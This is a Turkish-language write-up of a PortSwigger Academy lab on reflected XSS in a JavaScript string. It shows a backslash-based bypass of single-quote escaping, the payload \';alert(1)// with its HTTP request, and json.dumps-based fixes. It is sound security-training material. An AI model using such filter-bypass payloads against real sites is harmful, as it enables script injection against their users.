---
title: "Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped"
short_title: "Reflected XSS · JS string, backslash bypass"
slug: reflected-xss-js-string-angle-double-encoded-single-escaped
order: 22
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-html-encoded-single-quotes-escaped"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, reflected-xss, javascript-context, owasp-a03]
description: "Girdi, JavaScript string'i içinde yansıtılıyor; açılı ayraçlar ve çift tırnak HTML kodlanıyor, tek tırnak kaçışlanıyor ancak ters eğik çizgi kaçışlanmadığından filtre atlatılıyor."
tldr:
  vuln: "`search` parametresinde reflected XSS, JavaScript string bağlamında ters eğik çizgi bypass"
  impact: "Kurbanın tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "Tek tırnak kaçışlanıyor ancak ters eğik çizginin kendisi kaçışlanmıyor"
  fix: "Ters eğik çizgi dahil tüm özel karakterlerin bağlam duyarlı kaçışlanması"
---

## Senaryo

Blog uygulamasının arama özelliği, aranan terimi bir JavaScript string'i içinde yansıtıyor. Açılı ayraçlar ve çift tırnak HTML kodlanıyor, tek tırnak ters eğik çizgi ile kaçışlanıyor. Hedef bu filtreleri atlatarak `alert()` çağırmak.

## Keşif

Arama terimi JavaScript kaynak kodunda şöyle görünüyor:

```html
<script>
    var searchTerms = 'test';
</script>
```

Çeşitli özel karakterler denenerek filtreleme davranışı haritalanır:

| Girdi | Sonuç | Yorum |
|---|---|---|
| `<>"` | `&lt;&gt;&quot;` | HTML kodlanmış — `</script>` ile blok kırma çalışmaz |
| `test'` | `test\'` | Tek tırnak kaçışlanmış |
| `test\` | `test\` | Ters eğik çizgi **olduğu gibi** bırakılmış |

## Analiz

Kritik bulgu: ters eğik çizgi (`\`) kaçışlanmıyor. Bu durumda sunucunun kaçışlama mekanizması ters yüz edilebilir.

Sunucu `'` gördüğünde `\'` yazıyor. Peki girdi `\'` olursa?

```text
Girdi:    \'
Sunucu:   \'  → ters eğik çizgiyi kaçışlamıyor
          '   → tek tırnağı \'  yapar
Sonuç:    \\'
```

JavaScript motoru `\\'` dizisini şöyle okur:

- `\\` — kaçışlanmış ters eğik çizgi (literal `\` karakteri)
- `'` — string sonlandırıcı

Böylece string kapanmış olur ve sonrasına JavaScript kodu yazılabilir.

## İstismar

Payload:

```text
\';alert(1)//
```

Sunucu bu girdiyi şöyle işler:

```text
\  → olduğu gibi bırakılır: \
'  → kaçışlanır: \'

Ara sonuç: \\'
```

Sayfa kaynağında oluşan kod:

```html
<script>
    var searchTerms = '\\';alert(1)//';
</script>
```

JavaScript motoru bunu şöyle ayrıştırır:

1. `'\\'` — değeri `\` olan string (kaçışlanmış ters eğik çizgi).
2. `;` — deyim sonu.
3. `alert(1)` — yeni deyim, `alert` çalışır.
4. `//` — satırın geri kalanını yorum yapar (kapanmamış `'` ve `;` sorun çıkarmaz).

```http
GET /?search=%5C%27%3Balert(1)%2F%2F HTTP/2
```

## Kök neden

Uygulama tek tırnağı kaçışlarken ters eğik çizgiyi kaçışlamayı unutuyor. Saldırgan kendi ters eğik çizgisini ekleyerek sunucunun eklediği kaçışlama ters eğik çizgisini nötralize ediyor:

```text
Girdi:    \'
Sunucu:   \  +  \'   →   \\'
JS okur:  \\  +  '    →   "kaçışlanmış \" ve "string sonu"
```

Bu klasik bir "kaçışlama zinciri kırma" (escape sequence bypass) örneğidir.

## Düzeltme

JavaScript string bağlamında tüm özel karakterler eksiksiz kaçışlanmalı — özellikle ters eğik çizgi dahil:

```python
import json
safe = json.dumps(user_input)  # hem ' hem \ hem kontrol karakterlerini kaçışlar
output = f"<script>var searchTerms = {safe};</script>"
```

Daha güvenli alternatif, değeri HTML özniteliğinde tutup JavaScript'ten okumaktır:

```html
<div id="data" data-search="{% raw %}{{ user_input | e }}{% endraw %}"></div>
<script>
  var searchTerms = document.getElementById('data').dataset.search;
</script>
```

## Çıkarımlar

- Kaçışlama fonksiyonlarında ters eğik çizginin kendisinin kaçışlanmaması yaygın bir hatadır; test sırasında `\` karakteri her zaman denenmelidir.
- JS string bağlamında üç çıkış yolu vardır: (1) string sonlandırıcıyı kullanmak, (2) `</script>` ile HTML bloğu kırmak, (3) kaçışlama zincirini kırmak. Biri engellendiğinde diğerleri denenmelidir.
- `json.dumps()` veya eşdeğeri, JS string kaçışlaması için en güvenilir araçtır çünkü tüm özel karakterleri kapsar.
